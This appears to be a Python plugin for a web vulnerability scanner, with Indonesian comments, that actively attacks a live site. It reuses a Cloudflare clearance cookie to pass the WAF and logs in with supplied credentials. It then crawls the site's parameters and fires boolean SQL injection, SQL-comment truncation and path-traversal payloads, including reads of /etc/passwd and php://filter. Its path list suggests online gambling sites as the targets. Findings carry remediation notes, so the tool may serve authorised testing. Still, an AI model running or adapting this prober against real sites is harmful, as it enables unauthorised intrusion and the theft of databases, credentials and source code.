"""
XHackGuard - active probe
=========================

Membaca xhackguard-active.json di folder target, membuka sesi dengan cookie jar
yang sudah berisi cf_clearance, memetakan parameter, menyimpulkan charset yang
diterima tiap parameter, lalu mengonfirmasi boolean SQLi, IDOR lewat komentar,
dan path traversal. Semua request dibatasi max_requests dan diberi jeda.
"""
from __future__ import annotations

import json
import re
import urllib.parse
from pathlib import Path

from core.plugin_api import Finding, Plugin, ScanContext, Severity

from .http_client import Session

CFG_NAME = "xhackguard-active.json"
SENTINEL = "q1018"

PROBE_CHARS = ["'", '"', "=", ">", "<", ",", "*", "(", ")", " ", "-", "/", ".", "%", "#"]

SQL_BOOL = [
    ("{s}' AND '1'='1", "{s}' AND '1'='2"),
    ("{s}' AND 1=1-- ", "{s}' AND 1=2-- "),
    ("{s} AND 1=1", "{s} AND 1=2"),
    ("{s} AND 1=1-- ", "{s} AND 1=2-- "),
]
COMMENT_IDOR = ["{s}-- ", "{s}'-- ", "{s}%23"]
LFI = [
    "../../../../../../etc/passwd",
    "....//....//....//etc/passwd",
    "php://filter/convert.base64-encode/resource=index",
]

STATIC_SEGS = {
    "lobby", "history", "number", "deposit", "support", "referral", "promotion",
    "slot", "lottery", "casino", "poker", "bola", "esports", "arcade", "download",
    "vip", "register", "rules", "news", "data", "param", "json", "post",
    "ceklogin", "verifpin", "mobile", "assets", "game", "minigame",
}
LINK_RX = re.compile(r'(?:href|src|action)="([^"#]+)"', re.I)
JSON_RX = re.compile(r"(/json/[A-Za-z0-9_/\-]+)")


def _enc(value: str) -> str:
    return urllib.parse.quote(value, safe="")


class ActiveProbe(Plugin):
    id = "active.probe"
    name = "Active probe: sessioned SQLi / IDOR / LFI"
    description = ("Mengirim request bersesi dan berjeda ke instance hidup, "
                   "memetakan parameternya, menyimpulkan charset yang diterima, "
                   "lalu mengonfirmasi boolean SQLi, IDOR berbasis komentar, dan "
                   "path traversal.")
    version = "0.2.0"
    category = "recon"
    order = 500
    accepts = ("directory",)
    enabled_by_default = False

    def run(self, ctx: ScanContext):
        root = Path(ctx.root or ".")
        cfg_path = root / CFG_NAME
        if not cfg_path.exists():
            ctx.log(f"{self.id}: {CFG_NAME} tidak ada, dilewati")
            return ctx.summary()

        cfg = json.loads(cfg_path.read_text(encoding="utf-8"))
        ses = Session(cfg["base_url"], root / cfg.get("cookie_jar", "cookies.txt"),
                      cfg.get("user_agent", "Mozilla/5.0"),
                      delay=float(cfg.get("delay", 0.35)))
        budget = int(cfg.get("max_requests", 220))

        if cfg.get("login"):
            self._login(ctx, ses, cfg["login"])

        status, body = ses.fetch("/")
        if status == 403:
            ctx.report(Finding(
                title="Instance menantang klien, sesi belum sah",
                severity=Severity.INFO, category="recon", file="/",
                evidence=body[:200].decode("utf-8", "replace"),
                description="cf_clearance ditolak atau kedaluwarsa.",
                impact="Hasil probe bisa kosong tanpa benar-benar bersih.",
                remediation="Segarkan cf_clearance dari browser dan ulangi.",
                plugin_id=self.id, tags=["waf"]))
            ctx.log(f"{self.id}: diblokir WAF")
            return ctx.summary()

        targets = self._inventory(ctx, ses, cfg.get("seeds") or ["/"], budget)
        ctx.log(f"{self.id}: {len(targets)} parameter")

        for tpl, base_url in targets:
            if ses.requests > budget:
                ctx.log(f"{self.id}: budget {budget} habis")
                break
            ctx.check_cancel()
            self._probe(ctx, ses, tpl, base_url)

        ses.save(root / cfg.get("cookie_jar", "cookies.txt"))
        return ctx.summary()

    # -- auth ------------------------------------------------------------- #
    def _login(self, ctx, ses: Session, cfg: dict) -> None:
        _, body = ses.fetch("/")
        m = re.search(rb'name="csrf-token" content="([^"]+)"', body)
        if m:
            ses.token = m.group(1).decode()
        payload = json.dumps({
            "entered_login": cfg["user"],
            "entered_password": cfg["pass"],
        }).encode()
        status, body = ses.fetch(cfg.get("endpoint", "/json/post/ceklogin"),
                                 "POST", payload,
                                 {"Content-Type": "application/json",
                                  "Accept": "application/json"})
        ctx.log(f"{self.id}: login {status} {body[:100].decode(errors='replace')}")
        if b"redirect_index" not in body:
            return
        _, home = ses.fetch("/")
        m2 = re.search(rb'name="csrf-token" content="([^"]+)"', home)
        if m2:
            ses.token = m2.group(1).decode()

    # -- inventaris ------------------------------------------------------- #
    def _inventory(self, ctx, ses: Session, seeds, budget: int) -> list[tuple[str, str]]:
        found, queue, targets = [], list(seeds), []
        while queue and ses.requests < budget // 3:
            ctx.check_cancel()
            path = queue.pop(0)
            status, body = ses.fetch(path)
            if status != 200:
                continue
            text = body.decode("utf-8", "replace")
            for hit in LINK_RX.findall(text) + JSON_RX.findall(text):
                if hit.startswith("http"):
                    hit = urllib.parse.urlsplit(hit).path or "/"
                if hit in found:
                    continue
                if hit.endswith((".css", ".png", ".jpg", ".webp", ".svg", ".ico", ".gif", ".js")):
                    continue
                found.append(hit)
                if "?" not in hit and len(queue) < 40:
                    queue.append(hit)
        for path in found:
            targets.extend(self._templates(path))
        return targets[: int(60)]

    @staticmethod
    def _templates(url: str) -> list[tuple[str, str]]:
        out: list[tuple[str, str]] = []
        parts = urllib.parse.urlsplit(url)
        if parts.query:
            pairs = urllib.parse.parse_qsl(parts.query, keep_blank_values=True)
            for i, (key, _val) in enumerate(pairs):
                marked = list(pairs)
                marked[i] = (key, SENTINEL)
                tpl = urllib.parse.urlunsplit(
                    parts._replace(query=urllib.parse.urlencode(marked)))
                out.append((tpl, url))
            return out
        segs = parts.path.split("/")
        for i, seg in enumerate(segs):
            if len(seg) < 2 or not re.fullmatch(r"[A-Za-z0-9_\-]+", seg):
                continue
            if seg.lower() in STATIC_SEGS:
                continue
            marked = list(segs)
            marked[i] = SENTINEL
            tpl = urllib.parse.urlunsplit(parts._replace(path="/".join(marked)))
            out.append((tpl, url))
        return out

    # -- probe ------------------------------------------------------------ #
    def _send(self, ses: Session, tpl: str, payload: str):
        return ses.fetch(tpl.replace(SENTINEL, _enc(payload), 1))

    def _probe(self, ctx, ses: Session, tpl: str, base_url: str) -> None:
        base_status, base_body = ses.fetch(base_url)
        if base_status == 0 or base_status >= 400:
            return
        base_len = len(base_body)

        allowed = self._charset(ses, tpl, base_status, base_len)
        if not allowed:
            return
        ctx.log(f"{self.id}: {tpl} charset={''.join(sorted(allowed))}")

        if "=" in allowed and "'" in allowed:
            for tpl_t, tpl_f in SQL_BOOL:
                st_t, b_t = self._send(ses, tpl, tpl_t.format(s=SENTINEL))
                st_f, b_f = self._send(ses, tpl, tpl_f.format(s=SENTINEL))
                if st_t == 200 and st_f == 200 and abs(len(b_t) - len(b_f)) > 20:
                    self._sql_finding(ctx, tpl, tpl_t, tpl_f, len(b_t), len(b_f))
                    break

        if "-" in allowed:
            for tpl_c in COMMENT_IDOR:
                if "'" in tpl_c and "'" not in allowed:
                    continue
                st, b = self._send(ses, tpl, tpl_c.format(s=SENTINEL))
                if st == 200 and abs(len(b) - base_len) > 50:
                    self._idor_finding(ctx, tpl, tpl_c, base_len, len(b))
                    break

        if "/" in allowed:
            for tpl_l in LFI:
                st, b = self._send(ses, tpl, tpl_l)
                if st == 200 and (b"root:x:0:0" in b or b"bin/bash" in b):
                    self._lfi_finding(ctx, tpl, tpl_l, b)
                    break

    def _charset(self, ses: Session, tpl: str, base_status: int, base_len: int) -> set[str]:
        allowed: set[str] = set()
        for ch in PROBE_CHARS:
            st, b = self._send(ses, tpl, SENTINEL + ch)
            if st == base_status and abs(len(b) - base_len) <= 8:
                allowed.add(ch)
        return allowed

    # -- temuan ----------------------------------------------------------- #
    def _sql_finding(self, ctx, path, tpl_t, tpl_f, len_t, len_f):
        ctx.report(Finding(
            title="SQL injection boolean pada parameter URL",
            severity=Severity.HIGH, category="injection", file=path,
            evidence=f"{tpl_t} -> {len_t} byte\n{tpl_f} -> {len_f} byte",
            description=("Dua payload yang hanya berbeda pada nilai benar/salah "
                         "menghasilkan panjang respons berbeda, jadi parameter "
                         "masuk ke query tanpa binding."),
            impact="Seluruh basis data terbaca, termasuk kredensial pengguna.",
            remediation="Ganti interpolasi string dengan prepared statement berparameter.",
            cwe="CWE-89", owasp="A03:2021", plugin_id=self.id,
            tags=["sqli", "active"]))
        ctx.log(f"{self.id}: SQLi {path}")

    def _idor_finding(self, ctx, path, tpl, base_len, pay_len):
        ctx.report(Finding(
            title="Klausa query terpotong komentar (indikasi IDOR)",
            severity=Severity.MEDIUM, category="access-control", file=path,
            evidence=f"{tpl}\nbaseline {base_len} byte -> payload {pay_len} byte",
            description="Komentar SQL memotong sisa klausa, termasuk filter pemilik data.",
            impact="Data milik pengguna lain terbaca dengan menebak identifier.",
            remediation="Ikat ulang scope pemilik setelah parameter atau pakai klausa eksplisit.",
            cwe="CWE-639", owasp="A01:2021", plugin_id=self.id,
            tags=["idor", "active"]))
        ctx.log(f"{self.id}: IDOR {path}")

    def _lfi_finding(self, ctx, path, tpl, body):
        ctx.report(Finding(
            title="Path traversal membaca berkas di luar docroot",
            severity=Severity.HIGH, category="injection", file=path,
            evidence=f"{tpl}\n{body[:180].decode(errors='replace')}",
            description="Parameter menerima path relatif dan menampilkan isi berkas sistem.",
            impact="Kredensial konfigurasi dan kode sumber terbaca.",
            remediation="Normalisasi path dan batasi ke direktori yang diizinkan.",
            cwe="CWE-22", owasp="A01:2021", plugin_id=self.id,
            tags=["lfi", "active"]))
        ctx.log(f"{self.id}: LFI {path}")
